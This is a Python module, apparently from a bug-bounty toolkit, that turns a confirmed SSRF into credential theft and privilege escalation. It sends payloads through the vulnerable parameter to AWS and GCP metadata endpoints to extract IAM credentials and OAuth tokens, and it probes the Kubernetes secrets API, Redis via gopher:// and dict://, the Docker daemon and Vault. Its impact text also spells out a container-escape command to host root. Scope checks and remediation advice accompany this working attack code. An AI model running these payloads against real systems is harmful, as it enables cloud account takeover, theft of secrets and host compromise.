#!/usr/bin/env python3
"""
SSRF Escalation Module — SSRF → Privilege Escalation chain exploitation.

Takes confirmed SSRF findings and attempts to escalate to privilege escalation paths:
  AWS metadata → IAM creds → cloud account access
  GCP metadata → token → project access
  K8s API     → service account token → cluster admin
  Redis       → RCE via cron/SSH key write
  Docker API  → container escape → host root
  Vault       → secret read → cross-system access

Usage:
    bbh agents/ssrf_escalation.py --program acme --ssrf-url 'https://target.com/api/fetch?url='

    # With confirmed finding dict:
    bbh agents/ssrf_escalation.py --program acme --finding-json '{"url": "...", "param": "url", "method": "GET"}'

    # Dry run (detection only, no escalation requests):
    bbh agents/ssrf_escalation.py --program acme --ssrf-url '...' --dry-run

    # Import as module:
    from ssrf_escalation import run_escalation
    findings = run_escalation(ssrf_finding, program="acme")

A service counts as reached only when its own content comes back and the same
request for a dead address does not bring it. The app's normal answer, whatever
its status code, proves nothing. Exit: 0 every probe got an answer, 3 some did
not, 1 nothing was measured, 2 usage or scope.
"""

from __future__ import annotations

import argparse
import html
import json
import math
import re
import sys
import time
from dataclasses import dataclass, field
from datetime import datetime
from pathlib import Path

from typing import Iterator, Optional

import httpx

try:
    from agents.rate_limiter import create_http_limiter, host_from_url
    from agents.scope_validator import OutOfScopeError, ScopeValidator
except ModuleNotFoundError:  # run with agents/ itself on the path
    from rate_limiter import create_http_limiter, host_from_url
    from scope_validator import OutOfScopeError, ScopeValidator

# ── Logger ────────────────────────────────────────────────────────────────────
try:
    from subagent_logger import SubagentLogger
    _HAS_LOGGER = True
except ImportError:
    _HAS_LOGGER = False

# ── Paths ─────────────────────────────────────────────────────────────────────
BASE_OUTPUT = Path.home() / "Shared" / "bounty_recon"

# ── Timeout defaults ──────────────────────────────────────────────────────────
REQUEST_TIMEOUT = 25.0  # seconds per request


def _safe_log_span(log: Optional[SubagentLogger], **fields) -> None:
    if log is None:
        return
    try:
        log.log_span(**fields)
    except Exception:
        pass


# =============================================================================
# Dataclasses
# =============================================================================

@dataclass
class SSRFEscalationConfig:
    """Configuration for an escalation run."""
    ssrf_url: str
    ssrf_param: str
    ssrf_method: str = "GET"
    program: str = "general"
    dry_run: bool = False
    rate_limit: float = 1.0  # seconds between requests


@dataclass
class EscalationPath:
    """A single escalation path attempt."""
    name: str                    # e.g. "aws_metadata", "redis_cron"
    description: str
    success: bool = False
    evidence: str = ""
    escalation_steps: list[str] = field(default_factory=list)
    poc_url: str = ""
    impact: str = ""
    severity: str = "Unknown"
    cvss: str = ""
    recommendation: str = ""
    answered: int = 0            # probes that got a response
    errors: list[str] = field(default_factory=list)  # probes that got none, with the reason

    def failed(self, label: str, exc: Exception) -> None:
        self.errors.append(f"{label}: {type(exc).__name__}")

    def confirm(self, **result: str) -> None:
        self.success = True
        for name, value in result.items():
            setattr(self, name, value)
        self.escalation_steps.append(f"CONFIRMED: {self.evidence}")

    def missed(self, conclusion: str) -> None:
        """Record a negative result, saying how much of it was really measured."""
        if self.errors:
            self.escalation_steps.append(f"{len(self.errors)} probe(s) got no response: {'; '.join(self.errors)}")
        if self.answered:
            self.escalation_steps.append(conclusion)
        else:
            self.escalation_steps.append("NOT MEASURED: no probe got a response, so this path is still open")

    @property
    def outcome(self) -> str:
        if self.success:
            return "confirmed"
        return "not confirmed" if self.answered else "not measured"


@dataclass
class EscalationResult:
    """Result of a full escalation run."""
    ssrf_url: str
    ssrf_param: str
    program: str
    timestamp: str
    environment_detected: list[str]
    environment: dict[str, str]  # what each target's answer was, detected or not
    paths_attempted: list[EscalationPath]
    confirmed_escalations: list[EscalationPath]
    output_file: str = ""


# =============================================================================
# What a service's own answer looks like, and what a dead address gets
# =============================================================================

# Each service has one or more sets of patterns; a set matches when all of it is there.
SIGNATURES: dict[str, list[tuple[str, ...]]] = {
    "aws_metadata": [(r"\bami-launch-index\b", r"\binstance-id\b")],
    "aws_credentials": [("AccessKeyId", "SecretAccessKey")],
    "gcp_metadata": [(r"\binstance/\s+(?:\S+/\s+)*project/",)],
    "gcp_token": [('"access_token"', '"token_type"')],
    "azure_metadata": [('"azEnvironment"', '"vmId"')],
    "kubernetes_api": [(r'"kind"\s*:\s*"(?:Status|\w+List)"', r'"apiVersion"'), ('"gitVersion"', '"goVersion"')],
    "kubernetes_objects": [(r'"kind"\s*:\s*"\w+List"', '"apiVersion"', '"items"')],
    "redis": [(r"wrong number of arguments for 'get' command",), (r"-NOAUTH Authentication required",),
              (r"-DENIED Redis is running in protected mode",), (r"\+PONG\b",), (r"\bredis_version:",)],
    "redis_commands": [(r"\+PONG\b",), (r"\bredis_version:",)],
    "docker_api": [('"ApiVersion"', '"MinAPIVersion"'), ('"DockerRootDir"',), ('"ImageID"', '"NetworkSettings"')],
    "vault": [(r'"initialized"\s*:', r'"sealed"\s*:', r'"standby"\s*:')],
    "elasticsearch": [("You Know, for Search",)],
    "consul": [(r'"\d+\.\d+\.\d+\.\d+:8300"',)],
}

# Nothing answers on either, so what comes back is the app's own reply to a failed fetch.
DEAD_TARGETS = ("http://127.0.0.1:1/", "http://bbh-baseline.invalid/")


def shows(service: str, text: str) -> bool:
    """Whether ``text`` holds the service's own content, also when the app wrapped it in JSON or HTML."""
    text += "\n" + html.unescape(text).replace("\\n", "\n").replace('\\"', '"')
    return any(all(re.search(pattern, text) for pattern in patterns) for patterns in SIGNATURES[service])


class Prober:
    """Send targets through the SSRF at the program's pace and compare the answers with a dead address."""

    def __init__(self, config: SSRFEscalationConfig):
        self.config = config
        self.limiter = create_http_limiter(getattr(config, "program", "general"))
        self.gap = getattr(config, "rate_limit", 0.0)
        self.method = getattr(config, "ssrf_method", "GET").upper()
        if self.method not in ("GET", "POST"):
            raise ValueError(f"SSRF method {self.method!r} is not supported: use GET or POST")
        self.errors: list[str] = []
        self._dead: list[tuple[int, str]] | None = None

    def send(self, target: str, headers: dict[str, str] | None = None) -> httpx.Response:
        url, param = self.config.ssrf_url, self.config.ssrf_param
        self.limiter.wait_for_host(host_from_url(url))
        options = {"timeout": REQUEST_TIMEOUT, "follow_redirects": False, "headers": headers}
        if self.method == "POST" and "{" + param + "}" not in url:
            resp = httpx.post(url, data={param: target}, **options)
        else:
            resp = httpx.get(build_ssrf_url(url, param, target), **options)
        self.limiter.adapt_to_response(resp)
        time.sleep(self.gap)
        return resp

    @staticmethod
    def _answer(resp: httpx.Response, target: str) -> tuple[int, str]:
        """Status and body, without the target the app may have echoed."""
        return resp.status_code, resp.text.replace(html.escape(target), "").replace(target, "")

    @property
    def dead(self) -> list[tuple[int, str]]:
        """What the app says about an address where nothing answers. Empty when even that got no reply."""
        if self._dead is None:
            self._dead = []
            for target in DEAD_TARGETS:
                try:
                    self._dead.append(self._answer(self.send(target), target))
                except httpx.HTTPError as exc:
                    self.errors.append(f"dead address {target}: {type(exc).__name__}")
        return self._dead

    def differs(self, resp: httpx.Response, target: str) -> bool:
        return self._answer(resp, target) not in self.dead

    def reached(self, service: str, text: str) -> bool:
        return shows(service, text) and not any(shows(service, body) for _status, body in self.dead)

    def answers(self, path: EscalationPath, targets: list[tuple[str, str]],
                headers: dict[str, str] | None = None) -> Iterator[tuple[str, str]]:
        """Yield ``(label, text)`` for each target whose answer is not what a dead address gets."""
        if not self.dead:
            path.errors.extend(error for error in self.errors if error not in path.errors)
            return
        for label, target in targets:
            try:
                resp = self.send(target, headers)
            except httpx.HTTPError as exc:
                path.failed(label, exc)
                continue
            path.answered += 1
            if self.differs(resp, target):
                path.escalation_steps.append(f"{label}: HTTP {resp.status_code}, not what a dead address gets")
                yield label, resp.text


# =============================================================================
# Environment Detection
# =============================================================================

ENVIRONMENT_TARGETS = [
    ("aws_metadata", "http://169.254.169.254/latest/meta-data/"),
    ("gcp_metadata", "http://metadata.google.internal/computeMetadata/v1/"),
    ("azure_metadata", "http://169.254.169.254/metadata/instance?api-version=2021-02-01"),
    ("kubernetes_api", "https://kubernetes.default.svc/api/v1/namespaces"),
    ("redis", "http://localhost:6379/"),
    ("docker_api", "http://localhost:2375/version"),
    ("vault", "http://localhost:8200/v1/sys/health"),
    ("elasticsearch", "http://localhost:9200/"),
    ("consul", "http://localhost:8500/v1/status/leader"),
]

DETECTED, DIFFERENT, SAME = "detected", "different from a dead address, not recognised", "same as a dead address"


def detect_environment(prober: Prober) -> dict[str, str]:
    """Say for each internal service whether its own content came back, or what did."""
    states = {}
    for name, target in ENVIRONMENT_TARGETS:
        if not prober.dead:
            states[name] = "not measured: no answer for a dead address to compare with"
            continue
        try:
            resp = prober.send(target)
        except httpx.HTTPError as exc:
            states[name] = f"not measured: {type(exc).__name__}"
            continue
        states[name] = (DETECTED if prober.reached(name, resp.text)
                        else DIFFERENT if prober.differs(resp, target) else SAME)
    return states


# =============================================================================
# SSRF URL Builder
# =============================================================================

def build_ssrf_url(base_url: str, param: str, payload: str) -> str:
    """
    Inject the SSRF payload into the target URL.

    Handles:
      - ?param=value  (replace existing value)
      - ?param=       (replace empty value)
      - No param present (append ?param=payload)
      - Replaces {param} placeholder if present
    """
    from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit

    placeholder = "{" + param + "}"
    if placeholder in base_url:
        return base_url.replace(placeholder, payload)

    parts = urlsplit(base_url)
    query = parse_qsl(parts.query, keep_blank_values=True)
    updated = False
    new_query = []
    for key, value in query:
        if key == param:
            new_query.append((key, payload))
            updated = True
        else:
            new_query.append((key, value))
    if not updated:
        new_query.append((param, payload))
    return urlunsplit(
        (parts.scheme, parts.netloc, parts.path, urlencode(new_query), parts.fragment)
    )


# =============================================================================
# Escalation Path: AWS Metadata
# =============================================================================

def try_aws_metadata(config: SSRFEscalationConfig, prober: Prober | None = None) -> EscalationPath:
    """
    Attempt AWS metadata service exploitation via SSRF.

    Path: SSRF → AWS metadata (169.254.169.254) → IAM credentials → cloud account
    """
    path = EscalationPath(
        name="aws_metadata",
        description="AWS EC2 Instance Metadata Service exploitation via SSRF"
    )
    prober = prober or Prober(config)
    roles_url = "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
    role = ""
    for label, text in prober.answers(path, [
        ("meta-data/", "http://169.254.169.254/latest/meta-data/"),
        ("meta-data/iam/security-credentials/", roles_url),
        ("user-data/", "http://169.254.169.254/latest/user-data/"),
    ]):
        if prober.reached("aws_metadata", text):
            path.escalation_steps.append("The EC2 metadata listing came back")
        # The role listing is one bare name; anything else is not one.
        if label.endswith("security-credentials/"):
            if re.fullmatch(r"[\w+=,.@-]{1,64}", text.strip()):
                role = text.strip()
            else:
                path.escalation_steps.append(f"Not a bare role name: {text[:80]!r}. If it holds one, request {roles_url}ROLE")
    if role:
        for _label, text in prober.answers(path, [(f"credentials for {role}", roles_url + role)]):
            if prober.reached("aws_credentials", text):
                path.confirm(
                    evidence=f"AWS credentials leaked for role: {role}",
                    impact=(
                        "AWS EC2 IAM role credentials leaked via SSRF. Attacker can assume this IAM role "
                        "and perform actions authorized for the role (e.g., S3 data access, Lambda execution, "
                        "Secrets Manager access) depending on the role's attached policies."
                    ),
                    severity="Critical",
                    cvss="9.1 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H)",
                    recommendation=(
                        "Block access to the EC2 metadata service (169.254.169.254) from the application process. "
                        "Use IMDSv2 which requires a session token (PUT request). "
                        "Apply VPC endpoint for EC2 metadata service to prevent subnet-level access."
                    ),
                )
    if not path.success:
        path.missed("No IAM credentials in the responses")
    return path


# =============================================================================
# Escalation Path: GCP Metadata
# =============================================================================

def try_gcp_metadata(config: SSRFEscalationConfig, prober: Prober | None = None) -> EscalationPath:
    """
    Attempt GCP Compute Engine Metadata Server exploitation via SSRF.

    Path: SSRF → GCP metadata → OAuth2 access token → GCP project access
    """
    path = EscalationPath(
        name="gcp_metadata",
        description="GCP Compute Engine Metadata Server exploitation via SSRF"
    )
    prober = prober or Prober(config)
    root = "http://metadata.google.internal/computeMetadata/v1/"
    # The server only answers with this header, so it works only where the app passes it on.
    for _label, text in prober.answers(path, [
        ("project/", root + "project/project-id"),
        ("instance/name", root + "instance/name"),
        ("service-accounts/", root + "instance/service-accounts/"),
        ("token", root + "instance/service-accounts/default/token"),
    ], headers={"Metadata-Flavor": "Google"}):
        if prober.reached("gcp_token", text):
            path.confirm(
                evidence="GCP OAuth2 access token leaked via metadata service",
                impact=(
                    "GCP OAuth2 access token leaked via SSRF. Attacker can authenticate as the Compute Engine "
                    "service account and perform actions authorized for that account in its project."
                ),
                severity="Critical",
                cvss="9.1 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H)",
                recommendation=(
                    "Enable VPC firewall rules blocking access to the metadata server from application instances. "
                    "Use the --no-address flag on GCE instances to prevent external IP assignment. "
                    "Enable OS Login or Shielded VMs for additional hardening."
                ),
            )
            break
    if not path.success:
        path.missed("No access token in the responses")
    return path


# =============================================================================
# Escalation Path: Kubernetes
# =============================================================================

def try_k8s_escalation(config: SSRFEscalationConfig, prober: Prober | None = None) -> EscalationPath:
    """
    Attempt Kubernetes API exploitation via SSRF.

    Path: SSRF → K8s API → cluster objects without a token
    """
    path = EscalationPath(
        name="kubernetes",
        description="Kubernetes API server exploitation via SSRF"
    )
    prober = prober or Prober(config)
    reached = ""
    for label, text in prober.answers(path, [
        ("k8s_namespaces", "https://kubernetes.default.svc/api/v1/namespaces"),
        ("k8s_version", "https://kubernetes.default.svc/version"),
        ("k8s_secrets", "https://kubernetes.default.svc/api/v1/secrets"),
        ("k8s_kubelet_pods", "http://10.0.0.1:10255/pods"),
    ]):
        if prober.reached("kubernetes_objects", text):
            path.confirm(
                evidence=f"Kubernetes objects returned by: {label}",
                impact=(
                    "Kubernetes API reachable via SSRF without authentication. "
                    "An attacker could list secrets, pod logs, or execute commands in pods depending on RBAC."
                ),
                severity="Critical",
                cvss="9.3 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H)",
                recommendation=(
                    "Block access to the Kubernetes API server from application pods. "
                    "Enforce network policies to restrict pod-to-pod communication. "
                    "Enable RBAC and follow least-privilege principles for service accounts."
                ),
            )
            break
        if prober.reached("kubernetes_api", text):
            reached = reached or label
    if not path.success:
        path.missed("No Kubernetes objects in the responses")
        if reached:
            path.escalation_steps.append(f"The API itself answered at {reached} (version or access refusal), no objects")
    return path


# =============================================================================
# Escalation Path: Redis
# =============================================================================

def try_redis_escalation(config: SSRFEscalationConfig, prober: Prober | None = None) -> EscalationPath:
    """
    Attempt Redis exploitation via SSRF.

    Path: SSRF → Redis → run commands without a password

    NOTE: We do NOT write cron jobs or SSH keys, and read no keys. PING and INFO
    show whether commands run.
    """
    path = EscalationPath(
        name="redis",
        description="Redis server exploitation via SSRF (read/enumeration)"
    )
    prober = prober or Prober(config)
    reached = ""
    for label, text in prober.answers(path, [
        ("redis_http", "http://localhost:6379/"),
        ("redis_dict_info", "dict://localhost:6379/INFO"),
        ("redis_gopher_ping", "gopher://localhost:6379/_PING%0D%0A"),
    ]):
        if prober.reached("redis_commands", text):
            path.confirm(
                evidence=f"Redis ran a command without a password: {label}",
                impact=(
                    "Redis is reachable via SSRF without authentication. An attacker can read any data stored in "
                    "Redis, including session tokens, cached API keys, or application secrets. If Redis runs as root, "
                    "CONFIG rewrite attacks could overwrite startup scripts for persistent RCE."
                ),
                severity="High",
                cvss="8.6 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N)",
                recommendation=(
                    "Bind Redis to localhost only (127.0.0.1). Enable Redis AUTH. "
                    "Do not expose Redis port externally. Use network ACLs/firewall rules."
                ),
            )
            break
        if prober.reached("redis", text):
            reached = reached or label
    if not path.success:
        path.missed("No Redis command ran")
        if reached:
            path.escalation_steps.append(f"Redis itself answered at {reached} with an error, so it is reachable")
    return path


# =============================================================================
# Escalation Path: Docker
# =============================================================================

def try_docker_escalation(config: SSRFEscalationConfig, prober: Prober | None = None) -> EscalationPath:
    """
    Attempt Docker Daemon exploitation via SSRF.

    Path: SSRF → Docker API → container escape → host root
    """
    path = EscalationPath(
        name="docker",
        description="Docker Daemon API exploitation via SSRF"
    )
    prober = prober or Prober(config)
    for label, text in prober.answers(path, [
        ("docker_version", "http://localhost:2375/version"),
        ("docker_info", "http://localhost:2375/info"),
        ("docker_containers", "http://localhost:2375/v1.41/containers/json"),
    ]):
        if prober.reached("docker_api", text):
            path.confirm(
                evidence=f"Docker Daemon API answered without authentication: {label}",
                impact=(
                    "The Docker daemon answers without authentication. If the SSRF can also send POST with a body, "
                    "an attacker can create a privileged container, mount the host filesystem, and escape to host root: "
                    "docker run -v /:/host --privileged alpine chroot /host"
                ),
                severity="Critical",
                cvss="10.0 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H)",
                recommendation=(
                    "Do not expose the Docker daemon socket to application containers. "
                    "Use rootless Docker mode. Apply seccomp and AppArmor/SELinux profiles. "
                    "If Docker API must be exposed, use TLS mutual authentication."
                ),
            )
            break
    if not path.success:
        path.missed("No Docker API content in the responses")
    return path


# =============================================================================
# Escalation Path: Vault
# =============================================================================

def try_vault_escalation(config: SSRFEscalationConfig, prober: Prober | None = None) -> EscalationPath:
    """
    Check whether HashiCorp Vault is reachable via SSRF.

    Path: SSRF → Vault API. Its health page needs no token, so this shows reach, not secrets.
    """
    path = EscalationPath(
        name="vault",
        description="HashiCorp Vault reachable via SSRF"
    )
    prober = prober or Prober(config)
    for label, text in prober.answers(path, [("vault_health", "http://localhost:8200/v1/sys/health")]):
        if prober.reached("vault", text):
            path.confirm(
                evidence=f"HashiCorp Vault answered via SSRF: {label}",
                impact=(
                    "Vault's own health reply came back, so the app can reach it. No secret was read: "
                    "that needs a token or a policy that allows reads without one."
                ),
                severity="Medium",
                cvss="5.8 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:N/A:N)",
                recommendation=(
                    "Vault should not be reachable from application-side SSRF. "
                    "Use network policies to restrict access. Enable Vault's native IP restrictions. "
                    "Ensure Vault is deployed with strong authentication (Kubernetes SA, AppRole, etc.)."
                ),
            )
    if not path.success:
        path.missed("No Vault content in the responses")
    return path


# =============================================================================
# Run All Escalation Paths
# =============================================================================

def run_escalation(
    ssrf_finding: dict,
    program: str,
    dry_run: bool = False,
    rate_limit: float = 1.0,
) -> EscalationResult:
    """
    Main escalation entry point.

    Args:
        ssrf_finding: dict with keys: url, param, method (GET/POST), and optionally
                      ssrf_value (the payload that confirmed SSRF).
        program: bug bounty program name
        dry_run: if True, only run environment detection, no exploitation
        rate_limit: extra seconds between requests, on top of the program's pace

    Returns:
        EscalationResult with all attempted paths and confirmed escalations

    Raises:
        OutOfScopeError when the SSRF endpoint is not in the program's saved scope
    """
    param = ssrf_finding.get("param", "url")
    ScopeValidator(program, strict=True).validate_or_fail(build_ssrf_url(ssrf_finding["url"], param, "x"))

    # Setup logger
    log = None
    if _HAS_LOGGER:
        agent_id = f"ssrf_escalation_{datetime.now().strftime('%H%M%S')}"
        log = SubagentLogger("ssrf_escalation", program, agent_id)
        log.start(target=ssrf_finding.get("url", "unknown"))

    # Build config
    config = SSRFEscalationConfig(
        ssrf_url=ssrf_finding["url"],
        ssrf_param=param,
        ssrf_method=ssrf_finding.get("method", "GET"),
        program=program,
        dry_run=dry_run,
        rate_limit=rate_limit,
    )
    prober = Prober(config)

    if log:
        log.step(f"Starting SSRF escalation for {config.ssrf_url} on param {config.ssrf_param}")

    # ── Phase 1: Environment Detection ───────────────────────────────────
    if log:
        log.step("Phase 1: Environment detection...")

    env_start = time.time()
    environment = detect_environment(prober)
    detected = [name for name, state in environment.items() if state == DETECTED]
    env_bytes = len(json.dumps(detected).encode("utf-8", errors="replace"))
    _safe_log_span(
        log,
        span_type="tool",
        level="STEP",
        message="Tool: detect_environment",
        tool_name="detect_environment",
        tool_category="http_request",
        input_bytes=len(config.ssrf_url.encode("utf-8", errors="replace")),
        output_bytes=env_bytes,
        latency_ms=int((time.time() - env_start) * 1000),
        output_tokens_est=max(0, math.ceil(env_bytes / 4)),
        success=True,
    )

    if log:
        log.step(f"Environment detected: {', '.join(detected) if detected else 'none'}")

    # ── Phase 2: Escalation Attempts ────────────────────────────────────
    if log:
        log.step("Phase 2: Escalation attempts...")

    escalation_functions = {
        "aws_metadata": try_aws_metadata,
        "gcp_metadata": try_gcp_metadata,
        "kubernetes_api": try_k8s_escalation,
        "redis": try_redis_escalation,
        "docker_api": try_docker_escalation,
        "vault": try_vault_escalation,
    }

    all_paths: list[EscalationPath] = []
    confirmed: list[EscalationPath] = []

    # An answer that differs from a dead address is worth the follow-up requests even unrecognised.
    worth_trying = [name for name, state in environment.items() if state in (DETECTED, DIFFERENT)]
    for env_name in ([] if config.dry_run else worth_trying):
        if env_name in escalation_functions:
            if log:
                log.step(f"Attempting: {env_name}...")
            path_func = escalation_functions[env_name]
            path_start = time.time()
            result = path_func(config, prober)
            result_bytes = len(
                json.dumps(
                    {
                        "success": result.success,
                        "evidence": result.evidence,
                        "steps": result.escalation_steps,
                        "impact": result.impact,
                    },
                    sort_keys=True,
                ).encode("utf-8", errors="replace")
            )
            _safe_log_span(
                log,
                span_type="tool",
                level="STEP",
                message=f"Tool: {env_name}",
                tool_name=env_name,
                tool_category="http_request",
                input_bytes=len(config.ssrf_url.encode("utf-8", errors="replace")),
                output_bytes=result_bytes,
                latency_ms=int((time.time() - path_start) * 1000),
                output_tokens_est=max(0, math.ceil(result_bytes / 4)),
                success=result.success,
            )
            all_paths.append(result)
            if result.success:
                confirmed.append(result)
                if log:
                    log.result(f"CONFIRMED escalation: {env_name}")
                _safe_log_span(
                    log,
                    span_type="finding",
                    level="RESULT",
                    message=f"Finding: ssrf-escalation:{env_name}",
                    finding_fid=f"ssrf-escalation:{env_name}",
                    review_tier=result.severity,
                    duplicate=False,
                    finding_reward=0,
                    allocated_pte_lite=0,
                )
        else:
            if log:
                log.step(f"No escalation module for: {env_name}")

    if log:
        unmeasured = [item.name for item in all_paths if item.outcome == "not measured"]
        log.step(f"Escalation complete. {len(confirmed)}/{len(all_paths)} paths confirmed."
                 + (f" Not measured, no response: {', '.join(unmeasured)}." if unmeasured else ""))

    # ── Phase 3: Write Output ───────────────────────────────────────────
    result = EscalationResult(
        ssrf_url=config.ssrf_url,
        ssrf_param=config.ssrf_param,
        program=program,
        timestamp=datetime.now().isoformat(),
        environment_detected=detected,
        environment=environment,
        paths_attempted=all_paths,
        confirmed_escalations=confirmed,
    )

    output_file = write_output(result)
    result.output_file = output_file

    if log:
        log.result(f"Findings written to: {output_file}")
        log.finish(success=True)

    return result


# =============================================================================
# Output
# =============================================================================

def write_output(result: EscalationResult) -> str:
    """Write escalation findings to disk."""
    output_dir = BASE_OUTPUT / result.program / "ghost" / "ssrf_escalation"
    output_dir.mkdir(parents=True, exist_ok=True)

    date_str = datetime.now().strftime("%Y-%m-%d_%H%M%S_%f")  # one file per run, so none replaces another

    # Write JSON
    json_path = output_dir / f"escalation_{date_str}.json"
    with open(json_path, "w") as f:
        json.dump({
            "ssrf_url": result.ssrf_url,
            "ssrf_param": result.ssrf_param,
            "program": result.program,
            "timestamp": result.timestamp,
            "environment_detected": result.environment_detected,
            "environment": result.environment,
            "confirmed_count": len(result.confirmed_escalations),
            "paths_attempted": [
                {
                    "name": p.name,
                    "description": p.description,
                    "success": p.success,
                    "outcome": p.outcome,
                    "errors": p.errors,
                    "evidence": p.evidence,
                    "escalation_steps": p.escalation_steps,
                    "impact": p.impact,
                    "severity": p.severity,
                    "cvss": p.cvss,
                    "recommendation": p.recommendation,
                }
                for p in result.paths_attempted
            ],
        }, f, indent=2)

    # Write human-readable markdown
    md_path = output_dir / f"escalation_{date_str}.md"
    lines = [
        f"# SSRF → Privilege Escalation Report",
        f"",
        f"**Program:** {result.program}",
        f"**SSRF URL:** {result.ssrf_url}",
        f"**Parameter:** {result.ssrf_param}",
        f"**Date:** {result.timestamp}",
        f"",
        f"## Environment Detected",
        *(f"- {name}: {state}" for name, state in result.environment.items()),
        f"",
        f"## Confirmed Escalations ({len(result.confirmed_escalations)})",
    ]

    for i, path in enumerate(result.confirmed_escalations, 1):
        lines.extend([
            f"",
            f"### {i}. {path.description}",
            f"",
            f"**Severity:** {path.severity} | **CVSS:** {path.cvss}",
            f"",
            f"**Evidence:** {path.evidence}",
            f"",
            f"**Impact:** {path.impact}",
            f"",
            f"**Escalation Chain:**",
        ])
        for step in path.escalation_steps:
            lines.append(f"  1. {step}")

        lines.extend([
            f"",
            f"**Recommendation:** {path.recommendation}",
        ])

    lines.extend([
        f"",
        f"## All Paths Attempted",
        f"",
        f"| Path | Success | Severity | Evidence |",
        f"|------|---------|----------|----------|",
    ])

    for path in result.paths_attempted:
        status = {"confirmed": "✅ CONFIRMED", "not confirmed": "❌ NOT CONFIRMED"}.get(path.outcome, "⚠️ NOT MEASURED")
        evidence_short = (path.evidence[:60] + "...") if len(path.evidence) > 60 else path.evidence
        lines.append(f"| {path.name} | {status} | {path.severity} | {evidence_short} |")

    lines.extend([
        f"",
        f"*Report generated: {result.timestamp}*",
    ])

    with open(md_path, "w") as f:
        f.write("\n".join(lines))

    return str(md_path)


# =============================================================================
# CLI
# =============================================================================

def _parse_args(argv: list[str] | None = None) -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description="SSRF → Privilege Escalation escalation module.",
        epilog=__doc__,
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("--program", required=True, help="Bug bounty program name")
    parser.add_argument("--ssrf-url", help="Full SSRF URL (e.g. https://target.com/api/fetch?url=)")
    parser.add_argument("--param", default="url", help="SSRF-vulnerable parameter name (default: url)")
    parser.add_argument("--method", default="GET", type=str.upper, choices=("GET", "POST"),
                        help="GET puts the target in the query, POST sends it as a form field (default: GET)")
    parser.add_argument(
        "--finding-json",
        help="JSON string or file path containing a confirmed SSRF finding dict",
    )
    parser.add_argument(
        "--dry-run",
        action="store_true",
        help="Environment detection only — no exploitation attempts",
    )
    parser.add_argument(
        "--rate-limit",
        type=float,
        default=1.0,
        help="Extra seconds between requests, on top of the program's pace (default: 1.0)",
    )
    return parser.parse_args(argv or sys.argv[1:])


def main(argv: list[str] | None = None) -> int:
    args = _parse_args(argv)

    # Load finding from JSON if provided
    ssrf_finding: dict = {}

    if args.finding_json:
        if args.finding_json.startswith("{"):
            ssrf_finding = json.loads(args.finding_json)
        else:
            with open(args.finding_json) as f:
                ssrf_finding = json.load(f)
        ssrf_finding.setdefault("url", args.ssrf_url)
        ssrf_finding.setdefault("param", args.param)
        ssrf_finding.setdefault("method", args.method)
    elif args.ssrf_url:
        ssrf_finding = {
            "url": args.ssrf_url,
            "param": args.param,
            "method": args.method,
        }
    if not ssrf_finding.get("url"):
        print("[ssrf_escalation] Error: --ssrf-url, or --finding-json with a url, is required", file=sys.stderr)
        return 2

    print(f"[ssrf_escalation] Starting escalation for: {ssrf_finding['url']}")
    print(f"[ssrf_escalation] Program: {args.program} | Dry-run: {args.dry_run}")

    try:
        result = run_escalation(
            ssrf_finding=ssrf_finding,
            program=args.program,
            dry_run=args.dry_run,
            rate_limit=args.rate_limit,
        )
    except (OutOfScopeError, ValueError) as exc:
        print(f"[ssrf_escalation] Error: {exc}", file=sys.stderr)
        return 2

    print(f"\n[ssrf_escalation] === Results ===")
    print("Environment:")
    for name, state in result.environment.items():
        print(f"  {name}: {state}")
    print(f"Paths attempted: {len(result.paths_attempted)}")
    print(f"Confirmed escalations: {len(result.confirmed_escalations)}")

    for path in result.confirmed_escalations:
        print(f"\n  ✅ {path.name} ({path.severity})")
        print(f"     Evidence: {path.evidence}")
        print(f"     Impact: {path.impact[:100]}...")

    print(f"\n[ssrf_escalation] Report: {result.output_file}")

    unmeasured = [name for name, state in result.environment.items() if state.startswith("not measured")]
    if len(unmeasured) == len(result.environment):
        print("status: NOT MEASURED - no target could be compared with a dead address")
        return 1
    lost = sum(len(path.errors) for path in result.paths_attempted)
    if unmeasured or lost:
        print(f"status: INCOMPLETE - no answer for {', '.join(unmeasured) or 'part of the escalation'}"
              + (f"; {lost} escalation probe(s) got none" if lost else ""))
        return 3
    if set(result.environment.values()) == {SAME}:
        print("status: complete - every target got the dead-address answer: nothing is reachable, or this SSRF is blind")
    else:
        print("status: complete - every probe got an answer")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
